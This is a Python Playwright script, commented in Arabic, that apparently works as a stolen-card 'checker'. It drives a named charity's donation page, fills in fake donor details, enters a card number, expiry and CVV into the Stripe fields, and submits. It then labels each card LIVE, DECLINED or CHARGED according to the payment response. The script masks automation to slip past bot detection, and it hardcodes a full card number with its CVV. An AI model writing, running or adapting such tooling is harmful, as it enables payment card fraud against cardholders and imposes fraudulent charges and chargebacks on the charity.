import json
import random
import re
import sys
import uuid
from playwright.sync_api import sync_playwright

sys.stdout.reconfigure(line_buffering=True)

# ═══════════════════ Config ═══════════════════
BASE = "https://supportesd.org"
CAMPAIGN_ID = "esdallas-TEF-campaign"

USER_AGENT = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"


def check_card(card, playwright):
    """يفحص كارت واحد باستخدام Playwright"""

    browser = playwright.chromium.launch(
        headless=True,
        args=[
            "--no-sandbox",
            "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled",
        ],
    )
    context = browser.new_context(
        user_agent=USER_AGENT,
        viewport={"width": 390, "height": 844},
        locale="en-US",
    )
    context.add_init_script("""
        Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
        window.chrome = {runtime: {}};
    """)
    page = context.new_page()

    result = {"status": "ERROR", "message": "Unknown"}

    # Capture الـ GraphQL response
    def on_response(resp):
        if "graph_ql" in resp.url and "createPayment" in (resp.text() or ""):
            try:
                body = resp.text()
                result["graphql_response"] = body[:2000]
            except:
                pass

    page.on("response", on_response)

    try:
        # 1) افتح الصفحة
        print(f"[+] Opening {BASE}/campaigns/{CAMPAIGN_ID}/give/step-3...")
        page.goto(f"{BASE}/campaigns/{CAMPAIGN_ID}/give/step-3", wait_until="networkidle", timeout=60000)
        page.wait_for_timeout(3000)

        # 2) اختار Amount
        print("[+] Selecting amount...")
        try:
            # جرب يدوس على "Other" أو "Custom Amount" أو أي حاجة
            amount_btn = page.locator('text=/\\$5|Other|Custom/i').first
            if amount_btn.count() > 0:
                amount_btn.click()
                page.wait_for_timeout(1000)
        except:
            pass

        # 3) املأ الفورم
        print("[+] Filling form...")
        email = f"wafa{random.randint(1000, 9999)}@gmail.com"

        # Email
        try:
            page.fill('input[type="email"], input[name*="email"]', email, timeout=5000)
        except:
            pass

        # First Name
        try:
            page.fill('input[name*="firstName"], input[placeholder*="First"]', "Wafa", timeout=5000)
        except:
            pass

        # Last Name
        try:
            page.fill('input[name*="lastName"], input[placeholder*="Last"]', "Bro", timeout=5000)
        except:
            pass

        # Address
        try:
            page.fill('input[name*="address"], input[placeholder*="Address"]', "W35", timeout=5000)
        except:
            pass

        # City
        try:
            page.fill('input[name*="city"], input[placeholder*="City"]', "Los Angeles", timeout=5000)
        except:
            pass

        # Zip
        try:
            page.fill('input[name*="zip"], input[placeholder*="Zip"]', "90011", timeout=5000)
        except:
            pass

        # State
        try:
            page.select_option('select[name*="state"], select[placeholder*="State"]', "CA", timeout=5000)
        except:
            pass

        # 4) املأ الكارت (Stripe iframe)
        print("[+] Filling card...")
        try:
            # Card number
            card_input = page.frame_locator('iframe[title*="Secure card number"]').locator('input')
            card_input.fill(card["number"], timeout=10000)

            # Expiry
            exp_input = page.frame_locator('iframe[title*="Secure expiration"]').locator('input')
            exp_input.fill(f"{card['month']}{card['year'][-2:]}", timeout=10000)

            # CVV
            cvc_input = page.frame_locator('iframe[title*="Secure CVC"]').locator('input')
            cvc_input.fill(card["cvv"], timeout=10000)
        except Exception as e:
            print(f"[!] Card fill error: {e}")

        # 5) اضغط Donate
        print("[+] Clicking Donate...")
        try:
            donate_btn = page.locator('button:has-text("Donate"), button:has-text("Give"), button[type="submit"]').last
            donate_btn.click(timeout=10000)
        except Exception as e:
            print(f"[!] Donate button error: {e}")

        # 6) استنى الرد
        print("[+] Waiting for response...")
        page.wait_for_timeout(20000)

        # 7) صنف النتيجة
        if "graphql_response" in result:
            resp = result["graphql_response"]
            print(f"[+] GraphQL: {resp[:500]}")

            if "insufficient" in resp.lower() or "insufficient_funds" in resp.lower():
                result = {"status": "LIVE", "message": resp[:200]}
            elif "declined" in resp.lower() or "try_again_later" in resp.lower():
                result = {"status": "DECLINED", "message": resp[:200]}
            elif "paymentId" in resp:
                result = {"status": "CHARGED", "message": resp[:200]}
            else:
                result = {"status": "DECLINED", "message": resp[:200]}

        # لو مفيش GraphQL response، نصنف من الصفحة
        if result["status"] == "ERROR":
            page_text = page.inner_text("body")
            if "thank" in page_text.lower() or "success" in page_text.lower():
                result = {"status": "CHARGED", "message": "Thank you page detected"}
            else:
                result = {"status": "ERROR", "message": page_text[:200]}

    except Exception as e:
        result = {"status": "ERROR", "message": f"Exception: {str(e)[:200]}"}

    finally:
        browser.close()

    return result


def main():
    cards = [
        {"number": "5143773319207386", "month": "03", "year": "2028", "cvv": "287"},
    ]

    with sync_playwright() as playwright:
        for card in cards:
            print(f"\n{'='*60}")
            print(f"[*] Checking: {card['number'][:6]}...{card['number'][-4:]}")
            print(f"{'='*60}")
            result = check_card(card, playwright)
            print(f"[+] FINAL: {result}")
            if result["status"] == "CHARGED":
                break


if __name__ == "__main__":
    main()
